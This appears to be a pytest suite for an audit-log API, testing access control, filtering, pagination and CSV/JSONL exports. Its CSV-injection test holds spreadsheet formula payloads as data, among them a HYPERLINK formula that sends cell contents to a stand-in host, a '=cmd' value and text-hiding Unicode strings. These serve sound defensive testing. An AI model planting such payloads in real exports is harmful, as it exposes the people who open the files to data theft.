"""The audit log, read and exported over HTTP (the `audit` pack, AUD-01 to AUD-08).

Alice (user_a) administers the organization; Bob (user_b) is its member and administers another; Carol (user_c) is in
neither. Entries are written as rows, with times of the test's clock, except where a test lets the application write
them.
"""

from __future__ import annotations

import csv
import io
import json
import re
import uuid
from collections.abc import Iterator
from dataclasses import fields
from datetime import timedelta
from typing import Any

import pytest

from app.bootstrap import declarations
from app.kernel.errors import ForbiddenError, NotFoundError
from app.kernel.tenancy import Role
from app.modules.audit.domain import AUDIT_EXPORT, AUDIT_READ, AuditExportFormat, Filters
from app.modules.identity.domain import ExternalMembership
from tests.conftest import Harness, superuser_query

pytestmark = pytest.mark.db

ORG = "org_auditA"
OTHER_ORG = "org_auditB"
API = "/api/v1/audit-log"
ORG_API = f"/api/v1/orgs/{ORG}/audit-log"
EXPORT = f"{API}/export"
ORG_EXPORT = f"{ORG_API}/export"
# A spreadsheet reads a cell, or what follows a ";" where some split a line, as a formula when it starts like this.
FORMULA = re.compile(r"\s*[=+\-@\t\r\n\uff1d\uff0b\uff0d\uff20]")


@pytest.fixture
def app(harness: Harness) -> Harness:
    harness.directory.set("user_a", [ExternalMembership(ORG, Role.ADMIN)])
    harness.directory.set("user_b", [ExternalMembership(ORG, Role.MEMBER), ExternalMembership(OTHER_ORG, Role.ADMIN)])
    harness.directory.set("user_c", [])
    return harness


def user_id(h: Harness, user: str = "user_a") -> uuid.UUID:
    return h.context(user).user_id


def org_id(h: Harness, org: str = ORG) -> uuid.UUID:
    ctx = h.context("user_a" if org == ORG else "user_b", org)
    assert ctx.org_id is not None
    return ctx.org_id


def write(
    h: Harness,
    action: str = "thing:done",
    *,
    by: str | None = "user_a",
    org: str | None = ORG,
    ago: timedelta = timedelta(minutes=1),
    **columns: Any,
) -> int:
    """One entry, ``ago`` before the test's clock."""
    values: dict[str, Any] = {
        "actor_user_id": None if by is None else user_id(h, by),
        "org_id": None if org is None else org_id(h, org),
        "action": action,
        "outcome": "succeeded",
        "occurred_at": h.clock.now() - ago,
        **columns,
    }
    names = ", ".join(values)
    placeholders = ", ".join(["%s"] * len(values))
    [(entry,)] = superuser_query(
        h.database_url,
        f"INSERT INTO app.audit_log ({names}) VALUES ({placeholders}) RETURNING id",
        tuple(values.values()),
    )
    return int(entry)


def get(h: Harness, url: str = ORG_API, user: str = "user_a", **params: Any) -> Any:
    return h.client.get(url, params=params, headers=h.login(user))


def listed(h: Harness, url: str = ORG_API, user: str = "user_a", **params: Any) -> Any:
    response = get(h, url, user, **params)
    assert response.status_code == 200, response.text
    return response.json()


def actions(h: Harness, url: str = ORG_API, user: str = "user_a", **params: Any) -> list[str]:
    return [item["action"] for item in listed(h, url, user, **params)["items"]]


def export(h: Harness, url: str = ORG_EXPORT, user: str = "user_a", **body: Any) -> Any:
    return h.client.post(url, json={"format": "csv", **body}, headers=h.login(user))


def exported(h: Harness, url: str = ORG_EXPORT, user: str = "user_a", **body: Any) -> Any:
    response = export(h, url, user, **body)
    assert response.status_code == 200, response.text
    return response.json()


def rows(content: str) -> list[dict[str, str]]:
    return list(csv.DictReader(io.StringIO(content, newline="")))


def records(h: Harness, what: str) -> list[tuple[Any, ...]]:
    return superuser_query(
        h.database_url,
        "SELECT actor_user_id, org_id, action, target_type, target_id, outcome, request_id FROM app.audit_log "
        "WHERE action = %s ORDER BY id",
        (what,),
    )


def count(h: Harness) -> int:
    return int(superuser_query(h.database_url, "SELECT count(*) FROM app.audit_log")[0][0])


# -- Who reads what (AUD-01, AUD-02) ----------------------------------------------------------------------------------


def test_an_administrator_reads_every_entry_of_the_organization_newest_first(app: Harness) -> None:
    older = write(app, "older", by="user_a", ago=timedelta(minutes=3))
    newer = write(app, "newer", by="user_b", ago=timedelta(minutes=2))
    write(app, "personal", by="user_a", org=None)
    write(app, "elsewhere", by="user_b", org=OTHER_ORG)

    page = listed(app)

    assert [(item["id"], item["action"], item["you"]) for item in page["items"]] == [
        (str(newer), "newer", False),
        (str(older), "older", True),
    ]
    assert page["items"][0]["actor_user_id"] == str(user_id(app, "user_b"))
    assert page["next_cursor"] is None


def test_a_member_is_refused_and_told_nothing(app: Harness) -> None:
    write(app, "secret-thing", by="user_a")

    response = get(app, user="user_b")

    assert (response.status_code, response.json()["code"]) == (403, "FORBIDDEN")
    assert "secret-thing" not in response.text


@pytest.mark.parametrize("user", ["user_c", "user_b"])
def test_who_is_in_no_organization_or_administers_another_reads_nothing_of_this_one(app: Harness, user: str) -> None:
    """Carol is in no organization; Bob administers the other one, and in this one is only a member."""
    write(app, "ours", by="user_a")

    response = get(app, user=user)

    assert response.status_code == (404 if user == "user_c" else 403)
    assert "ours" not in response.text


def test_an_administrator_of_one_organization_reads_no_other(app: Harness) -> None:
    write(app, "ours", by="user_a")
    write(app, "theirs", by="user_b", org=OTHER_ORG)

    assert get(app, f"/api/v1/orgs/{OTHER_ORG}/audit-log", "user_a").status_code == 404
    assert actions(app, f"/api/v1/orgs/{OTHER_ORG}/audit-log", "user_b") == ["theirs"]


def test_your_own_log_holds_your_entries_of_your_personal_context_only(app: Harness) -> None:
    write(app, "mine", by="user_a", org=None)
    write(app, "mine-in-the-organization", by="user_a")
    write(app, "another-users", by="user_b", org=None)

    assert actions(app, API) == ["mine"]
    assert actions(app, API, "user_b") == ["another-users"]


def test_the_entries_the_application_writes_are_listed_as_they_are(app: Harness) -> None:
    """The log knows no action by name: what the kernel wrote for a project is read back, its request ID and all."""
    created = app.client.post(f"/api/v1/orgs/{ORG}/projects", json={"name": "Roadmap"}, headers=app.login("user_a"))
    assert created.status_code == 201
    project = f"/api/v1/orgs/{ORG}/projects/{created.json()['id']}"
    assert app.client.delete(project, headers=app.login("user_b")).status_code == 403
    request_id = "audit-test-request-1"
    removed = app.client.delete(project, headers={**app.login("user_a"), "X-Request-ID": request_id})
    assert removed.status_code == 204

    [done, denied] = listed(app)["items"]

    assert (done["action"], done["outcome"], done["target_type"], done["target_id"], done["request_id"]) == (
        "project:delete",
        "succeeded",
        "project",
        created.json()["id"],
        request_id,
    )
    assert (denied["action"], denied["outcome"], denied["you"]) == ("project:delete", "denied", False)


# -- What an entry shows (AUD-03, AUD-06) -----------------------------------------------------------------------------


def test_an_entry_shows_that_someone_acted_for_the_user_and_not_who(app: Harness) -> None:
    write(app, "for-them", impersonator_clerk_id="user_support_agent")
    write(app, "by-themselves", ago=timedelta(minutes=2))

    response = get(app)

    assert [item["impersonated"] for item in response.json()["items"]] == [True, False]
    assert "user_support_agent" not in response.text


def test_an_entry_whose_user_is_gone_and_one_with_no_target_say_so(app: Harness) -> None:
    write(app, "orphan", by=None)

    [item] = listed(app)["items"]

    assert (item["actor_user_id"], item["you"]) == (None, False)
    assert (item["target_type"], item["target_id"], item["request_id"]) == (None, None, None)


def test_the_strings_of_a_row_are_shown_without_what_hides_or_reorders_text(app: Harness) -> None:
    hidden = "a\u202eb\u200bc\ndone\x07!"
    write(app, hidden, target_type=hidden, target_id=hidden, request_id=hidden)

    [item] = listed(app)["items"]

    assert (item["action"], item["target_type"], item["target_id"], item["request_id"]) == ("abc done!",) * 4


# -- Filters (AUD-04) -------------------------------------------------------------------------------------------------


@pytest.fixture
def mixed(app: Harness) -> Harness:
    write(app, "project:create", by="user_a", target_type="project", ago=timedelta(hours=4))
    write(app, "project:delete", by="user_b", target_type="project", outcome="denied", ago=timedelta(hours=3))
    write(app, "file:create", by="user_a", target_type="file", outcome="failed", ago=timedelta(hours=2))
    write(app, "file:delete", by="user_b", target_type="file", ago=timedelta(hours=1))
    return app


ALL = ["file:delete", "file:create", "project:delete", "project:create"]


@pytest.mark.parametrize(
    ("params", "found"),
    [
        ({"action": "project:delete"}, ["project:delete"]),
        ({"action": "project"}, []),
        ({"actor": "user_b"}, ["file:delete", "project:delete"]),
        ({"target_type": "file"}, ["file:delete", "file:create"]),
        ({"outcome": "succeeded"}, ["file:delete", "project:create"]),
        ({"outcome": "denied"}, ["project:delete"]),
        ({"since": timedelta(hours=2)}, ["file:delete", "file:create"]),
        ({"until": timedelta(hours=2)}, ["project:delete", "project:create"]),
        ({"since": timedelta(hours=3), "until": timedelta(hours=1)}, ["file:create", "project:delete"]),
        ({"actor": "user_b", "target_type": "file", "outcome": "succeeded"}, ["file:delete"]),
        ({"actor": "user_b", "action": "file:create"}, []),
    ],
    ids=[
        "action",
        "action-is-exact",
        "actor",
        "target-type",
        "succeeded",
        "denied",
        "since-includes-its-time",
        "until-excludes-its-time",
        "range",
        "together",
        "together-none",
    ],
)
def test_the_entries_are_filtered(mixed: Harness, params: dict[str, Any], found: list[str]) -> None:
    given = dict(params)
    for name in ("since", "until"):
        if name in given:
            given[name] = (mixed.clock.now() - given[name]).isoformat()
    if "actor" in given:
        given["actor"] = str(user_id(mixed, given["actor"]))

    assert actions(mixed, **given) == found
    assert [row["action"] for row in rows(exported(mixed, **given)["content"])] == found


def test_the_furthest_times_that_can_be_written_are_filters_like_any(app: Harness) -> None:
    write(app, "thing:done", by="user_a")

    ends = {"since": "0001-01-01T00:00:00+14:00", "until": "9999-12-31T23:59:59-14:00"}
    assert actions(app, **ends) == ["thing:done"]


def test_the_personal_log_cannot_be_filtered_into_another_users(app: Harness) -> None:
    write(app, "another-users", by="user_b", org=None)

    assert actions(app, API, actor=str(user_id(app, "user_b"))) == []
    assert rows(exported(app, EXPORT, actor=str(user_id(app, "user_b")))["content"]) == []


@pytest.mark.parametrize(
    "params",
    [
        {"outcome": "maybe"},
        {"actor": "not-a-uuid"},
        {"since": "2026-06-01T00:00:00"},  # no time zone: which moment is it?
        {"until": "yesterday"},
        {"action": "a\x00b"},
        {"target_type": "a\x00b"},
        {"action": "x" * 201},
        {"limit": 0},
        {"limit": 101},
    ],
    ids=["outcome", "actor", "naive-since", "until", "nul-action", "nul-target-type", "long", "limit-0", "limit-101"],
)
def test_a_filter_that_cannot_be_read_is_refused_not_an_error(app: Harness, params: dict[str, Any]) -> None:
    assert get(app, **params).status_code == 422


# -- Pages (AUD-04) ---------------------------------------------------------------------------------------------------


def cursor_of(at: str, entry: str) -> str:
    import base64

    return base64.urlsafe_b64encode(f"{at}|{entry}".encode()).decode().rstrip("=")


@pytest.mark.parametrize(
    "cursor",
    [
        "nope",
        cursor_of("2026-06-01T00:00:00", "1"),  # no time zone
        cursor_of("2026-06-01T00:00:00+00:00", "0"),
        cursor_of("2026-06-01T00:00:00+00:00", str(2**63)),
        cursor_of("2026-06-01T00:00:00+00:00", "one"),
        cursor_of("when", "1"),
    ],
)
def test_a_cursor_that_is_not_one_is_refused(app: Harness, cursor: str) -> None:
    response = get(app, cursor=cursor)

    assert (response.status_code, response.json()["code"]) == (400, "INVALID_REQUEST")
    assert export(app, cursor=cursor).status_code == 400


def walk(h: Harness, url: str = ORG_API, limit: int = 2, between: Any = None) -> Iterator[dict[str, Any]]:
    cursor: str | None = None
    while True:
        page = listed(h, url, limit=limit, **({"cursor": cursor} if cursor else {}))
        yield from page["items"]
        cursor = page["next_cursor"]
        if cursor is None:
            return
        if between is not None:
            between()


def test_pages_neither_repeat_nor_miss_an_entry_while_others_are_written(app: Harness) -> None:
    """Three of the five entries are of one instant, as those of one transaction are: the number decides among them."""
    written = [write(app, f"old-{n}", ago=timedelta(hours=1)) for n in range(3)]
    written = [write(app, "oldest", ago=timedelta(hours=2)), *written, write(app, "latest", ago=timedelta(minutes=30))]
    newer = iter(range(100))

    def write_newer() -> None:
        write(app, "meanwhile", ago=timedelta(seconds=-next(newer)))

    seen = [int(item["id"]) for item in walk(app, between=write_newer)]

    newest_first = [written[4], written[3], written[2], written[1], written[0]]
    assert seen == newest_first
    assert next(newer) > 0  # entries were written between the pages


def test_the_last_page_says_that_it_is_the_last(app: Harness) -> None:
    for n in range(4):
        write(app, f"a{n}", ago=timedelta(minutes=n))

    first = listed(app, limit=2)
    second = listed(app, limit=2, cursor=first["next_cursor"])

    assert [item["action"] for item in second["items"]] == ["a2", "a3"]
    assert second["next_cursor"] is None


def test_reading_writes_nothing(app: Harness) -> None:
    write(app, "one")
    before = count(app)

    assert get(app).status_code == 200
    assert get(app, API).status_code == 200
    assert get(app, user="user_b").status_code == 403

    assert count(app) == before


# -- Exports (AUD-05, AUD-07) -----------------------------------------------------------------------------------------


def test_an_export_as_csv_holds_the_entries_and_is_recorded(app: Harness) -> None:
    write(app, "older", ago=timedelta(minutes=3), target_type="project", target_id="p1", request_id="r1")
    write(app, "newer", by="user_b", ago=timedelta(minutes=2), impersonator_clerk_id="user_support_agent")

    response = app.client.post(
        ORG_EXPORT, json={"format": "csv"}, headers={**app.login("user_a"), "X-Request-ID": "audit-export-req1"}
    )

    assert response.status_code == 200, response.text
    body = response.json()
    assert (body["format"], body["entries"], body["more"], body["next_cursor"]) == ("csv", 2, False, None)
    assert body["filename"] == "audit-log-2026-05-01-2026-06-01.csv"
    assert (body["since"], body["until"]) == ("2026-05-01T12:00:00Z", "2026-06-01T12:00:00Z")
    header = body["content"].splitlines()[0]
    assert header == (
        '"id","occurred_at","actor_user_id","action","target_type","target_id","outcome","request_id","impersonated"'
    )
    [newer, older] = rows(body["content"])
    assert (newer["action"], newer["impersonated"], newer["target_id"]) == ("newer", "true", "")
    assert older == {
        "id": older["id"],
        "occurred_at": "2026-06-01T11:57:00+00:00",
        "actor_user_id": str(user_id(app)),
        "action": "older",
        "target_type": "project",
        "target_id": "p1",
        "outcome": "succeeded",
        "request_id": "r1",
        "impersonated": "false",
    }
    assert records(app, "audit_log:export") == [
        (user_id(app), org_id(app), "audit_log:export", "audit_log", "csv", "succeeded", "audit-export-req1")
    ]
    assert "user_support_agent" not in response.text
    # The export is in the log from then on, and was not in itself.
    assert actions(app)[0] == "audit_log:export"


def test_an_export_as_json_lines_holds_the_same_entries(app: Harness) -> None:
    write(app, "older", ago=timedelta(minutes=3))
    write(app, "newer", by=None, ago=timedelta(minutes=2), target_type="project", target_id="p1")

    body = exported(app, format="jsonl")

    assert (body["format"], body["entries"], body["filename"].endswith(".jsonl")) == ("jsonl", 2, True)
    newer, older = [json.loads(line) for line in body["content"].splitlines()]
    assert body["content"].endswith("\n")
    assert (newer["action"], newer["actor_user_id"], newer["target_id"]) == ("newer", None, "p1")
    assert (older["action"], older["actor_user_id"], older["impersonated"]) == ("older", str(user_id(app)), False)
    assert [row[4] for row in records(app, "audit_log:export")] == ["jsonl"]


def test_your_own_export_is_recorded_in_your_log(app: Harness) -> None:
    write(app, "mine", org=None)
    write(app, "in-the-organization")

    body = exported(app, EXPORT)

    assert [row["action"] for row in rows(body["content"])] == ["mine"]
    assert [(row[0], row[1], row[5]) for row in records(app, "audit_log:export")] == [(user_id(app), None, "succeeded")]
    assert actions(app, API) == ["audit_log:export", "mine"]


@pytest.mark.parametrize(
    "value",
    [
        '=HYPERLINK("https://example.test/?"&A1,"open")',
        "+1+1",
        "-2+3",
        "@SUM(A1:A2)",
        "\uff1d1+1",
        "\uff0b1",
        "\uff0d1",
        "\uff20SUM(A1)",
        "a;=1+1",
        "a; +1",
        "x;y;@z",
        ';="',
        'x;"=1+1;y',  # where a line is split at ";", the quote opens a cell, and the formula starts that cell
        "|=1",  # not a formula: left alone
        "a=b",
    ],
)
def test_no_cell_of_an_exported_file_starts_a_formula(app: Harness, value: str) -> None:
    write(app, value, target_type=value, target_id=value, request_id=value)

    content = exported(app)["content"]
    [row] = rows(content)

    for cell in row.values():
        assert not any(FORMULA.match(part) for part in cell.split(";")), cell
    # The file as a spreadsheet that splits its lines at ";" reads it.
    for cells in csv.reader(io.StringIO(content), delimiter=";"):
        assert not [cell for cell in cells if FORMULA.match(cell)], cells
    # Nothing is lost: the value is the cell with the quotes it was given taken out again.
    assert row["action"].replace("'", "") == value.replace("'", "")
    assert row["target_id"] == row["target_type"] == row["request_id"] == row["action"]
    # JSON Lines is read by programs, not spreadsheets: there the value is as it was written.
    assert json.loads(exported(app, format="jsonl")["content"].splitlines()[-1])["action"] == value


def test_an_export_holds_what_hides_or_reorders_text_in_no_cell(app: Harness) -> None:
    write(app, "=\u200b1\u202e+2\n@x\t-y", target_id="\r=cmd")

    [row] = rows(exported(app)["content"])

    assert (row["action"], row["target_id"]) == ("'=1+2 @x -y", "'=cmd")


# -- The bounds of an export (AUD-05) ---------------------------------------------------------------------------------


def moment(h: Harness, **ago: float) -> str:
    return (h.clock.now() - timedelta(**ago)).isoformat()


def test_an_export_with_no_end_holds_what_the_database_dates_a_little_after_the_applications_now(
    app: Harness,
) -> None:
    """The database dates the entries, by its own clock: an end that nobody gave must not cut them off."""
    write(app, "just-done", ago=timedelta(seconds=-30))

    assert [row["action"] for row in rows(exported(app)["content"])] == ["just-done"]


def test_an_export_covers_the_last_31_days_when_no_range_is_given(app: Harness) -> None:
    write(app, "within", ago=timedelta(days=30))
    write(app, "before", ago=timedelta(days=32))

    assert [row["action"] for row in rows(exported(app)["content"])] == ["within"]


def test_an_export_with_an_end_alone_covers_the_31_days_before_it(app: Harness) -> None:
    write(app, "within", ago=timedelta(days=60))
    write(app, "after", ago=timedelta(days=1))

    body = exported(app, until=moment(app, days=40))

    assert [row["action"] for row in rows(body["content"])] == ["within"]


@pytest.mark.parametrize(
    "days",
    [(31.05, 0), (40, 2), (1, 2), (1, 1)],
    ids=["31-days-and-more-than-an-hour", "38-days", "ends-before-it-begins", "empty"],
)
def test_a_range_over_31_days_or_backwards_is_refused_and_exports_nothing(
    app: Harness, days: tuple[float, float]
) -> None:
    write(app, "one")
    before = count(app)

    response = export(app, since=moment(app, days=days[0]), until=moment(app, days=days[1]))

    assert (response.status_code, response.json()["code"]) == (400, "INVALID_REQUEST")
    assert count(app) == before


@pytest.mark.parametrize(
    "body",
    [
        {"since": "0001-01-01T00:00:00+00:00"},
        {"until": "0001-01-01T00:00:00+00:00"},
        {"since": "2026-05-01T00:00:00+00:00"},  # alone and more than 31 days ago
        {"since": "2027-01-01T00:00:00+00:00"},  # alone and in the future
    ],
    ids=["year-one-since", "year-one-until", "since-too-old", "since-ahead"],
)
def test_a_range_with_one_end_that_cannot_be_is_refused(app: Harness, body: dict[str, str]) -> None:
    assert export(app, **body).status_code == 400


def test_31_days_of_a_calendar_whose_clocks_were_turned_back_are_a_range(app: Harness) -> None:
    """The page asks for whole days of the reader's calendar. October in Berlin, from its first midnight to the one
    that ends it, is 31 days and the hour the clocks were turned back."""
    body = exported(app, since="2026-10-01T00:00:00+02:00", until="2026-11-01T00:00:00+01:00")

    assert (body["since"], body["until"]) == ("2026-10-01T00:00:00+02:00", "2026-11-01T00:00:00+01:00")


def test_exactly_31_days_is_a_range(app: Harness) -> None:
    write(app, "first", ago=timedelta(days=31))

    body = exported(app, since=moment(app, days=31), until=moment(app, seconds=0))

    assert [row["action"] for row in rows(body["content"])] == ["first"]


@pytest.mark.parametrize(
    "body",
    [
        {},
        {"format": "xlsx"},
        {"format": "csv", "since": "2026-05-20T00:00:00"},
        {"format": "csv", "limit": 100000},
        {"format": "csv", "action": "a\x00b"},
        {"format": "csv", "outcome": "maybe"},
        {"format": "csv", "action": "\ud800"},
    ],
    ids=["no-format", "format", "naive", "unknown-field", "nul", "outcome", "surrogate"],
)
def test_a_request_that_cannot_be_read_is_refused_not_an_error(app: Harness, body: dict[str, Any]) -> None:
    response = app.client.post(
        ORG_EXPORT,
        content=json.dumps(body),
        headers={**app.login("user_a"), "Content-Type": "application/json"},
    )

    assert response.status_code == 422


def many(h: Harness, number: int, target_id: str = "t") -> None:
    """``number`` entries of the organization, a second apart, ending a minute ago."""
    superuser_query(
        h.database_url,
        "INSERT INTO app.audit_log (occurred_at, actor_user_id, org_id, action, target_type, target_id, outcome) "
        "SELECT %s::timestamptz - make_interval(secs => n), %s, %s, 'thing:done', 'thing', %s, 'succeeded' "
        "FROM generate_series(1, %s) AS n",
        (h.clock.now() - timedelta(minutes=1), user_id(h), org_id(h), target_id, number),
    )


def parts(h: Harness, export_format: str) -> Iterator[tuple[int, Any]]:
    """Each part of an export, followed to its end as the answer says to."""
    body: dict[str, Any] = {"format": export_format}
    while True:
        response = export(h, **body)
        assert response.status_code == 200, response.text
        answer = response.json()
        yield len(response.content), answer
        if not answer["more"]:
            assert answer["next_cursor"] is None
            return
        body |= {key: answer[key] for key in ("since", "until")} | {"cursor": answer["next_cursor"]}


def ids(answer: Any) -> list[str]:
    if answer["format"] == "csv":
        return [row["id"] for row in rows(answer["content"])]
    return [str(json.loads(line)["id"]) for line in answer["content"].splitlines()]


def test_an_export_holds_at_most_10000_entries_and_says_when_there_are_more(app: Harness) -> None:
    many(app, 10_005)

    (size, first), (_, second) = list(parts(app, "csv"))

    assert (first["entries"], first["more"], second["entries"], second["more"]) == (10_000, True, 5, False)
    assert size < 4_500_000
    together = ids(first) + ids(second)
    assert len(together) == len(set(together)) == 10_005


@pytest.mark.parametrize("export_format", ["csv", "jsonl"])
def test_an_export_of_long_values_stays_under_the_size_a_response_may_have(app: Harness, export_format: str) -> None:
    """10,000 entries whose values are as long as a value shown may be, of quotes, which the answer escapes."""
    many(app, 6_000, target_id='"' * 1_000)

    sizes, answers = zip(*parts(app, export_format), strict=True)

    assert max(sizes) < 4_500_000
    assert [answer["more"] for answer in answers][:-1] == [True] * (len(answers) - 1)
    together = [entry for answer in answers for entry in ids(answer)]
    assert len(together) == len(set(together)) == 6_000


def test_exports_are_limited_to_10_an_hour_for_each_user(app: Harness) -> None:
    write(app, "one")
    for n in range(10):
        url = ORG_EXPORT if n % 2 else EXPORT
        assert export(app, url).status_code == 200

    refused = export(app)

    assert (refused.status_code, refused.json()["code"]) == (429, "RATE_LIMITED")
    assert int(refused.headers["Retry-After"]) == 60 * 60
    assert len(records(app, "audit_log:export")) == 10
    assert export(app, f"/api/v1/orgs/{OTHER_ORG}/audit-log/export", "user_b").status_code == 200
    app.clock.advance(hours=1)
    assert export(app).status_code == 200


def test_a_request_that_is_not_an_export_is_not_counted(app: Harness) -> None:
    for _ in range(12):
        assert export(app, since=moment(app, days=60), until=moment(app, days=0)).status_code == 400

    assert export(app).status_code == 200


def test_a_refused_export_is_recorded_and_costs_no_export(app: Harness) -> None:
    write(app, "secret-thing")
    for _ in range(12):
        response = export(app, user="user_b")
        assert (response.status_code, response.json()["code"]) == (403, "FORBIDDEN")
        assert "secret-thing" not in response.text

    refusals = records(app, "audit_log:export")
    assert {(row[0], row[1], row[4], row[5]) for row in refusals} == {
        (user_id(app, "user_b"), org_id(app), "csv", "denied")
    }
    assert len(refusals) == 12
    assert export(app, EXPORT, "user_b").status_code == 200


@pytest.mark.parametrize(("change", "refusal"), [("demoted", ForbiddenError), ("removed", NotFoundError)])
def test_an_administrator_who_lost_the_role_exports_and_reads_nothing(
    app: Harness, change: str, refusal: type[Exception]
) -> None:
    """The role is checked again inside the export's transaction, and the database's policy reads it too: a context
    resolved while the user administered the organization is not enough."""
    write(app, "secret-thing")
    context = app.context("user_a", ORG)
    statement = (
        "UPDATE app.organization_memberships SET role = 'member' WHERE org_id = %s AND user_id = %s"
        if change == "demoted"
        else "DELETE FROM app.organization_memberships WHERE org_id = %s AND user_id = %s"
    )
    superuser_query(app.database_url, statement, (context.org_id, context.user_id))
    service = app.container.audit.service

    with pytest.raises(refusal):
        service.export(context, AuditExportFormat.CSV, Filters(), None, "request-1")

    assert service.page(context, Filters(), None, 20).entries == []
    assert [row[5] for row in records(app, "audit_log:export")] == ["denied"]


def test_the_log_is_reached_by_its_own_routes_alone(harness: Harness) -> None:
    """AUD-01: no other surface reads it. Whatever a module offers (a route, a tool of an agent or of the assistant,
    a resource, a prompt, a search source, a first step, a file of rows) declares what authorizes it, and nothing but
    the four routes declares the log's permissions; the pack itself offers its routes and nothing else."""
    contributions = harness.container.contributions()

    declaring = {where for where, needed in declarations(contributions) if needed in (AUDIT_READ, AUDIT_EXPORT)}

    assert declaring == {
        "GET /api/v1/audit-log",
        "POST /api/v1/audit-log/export",
        "GET /api/v1/orgs/{org_id}/audit-log",
        "POST /api/v1/orgs/{org_id}/audit-log/export",
    }
    offered = harness.container.audit.contribution
    assert [part.name for part in fields(offered) if getattr(offered, part.name)] == ["routers"]
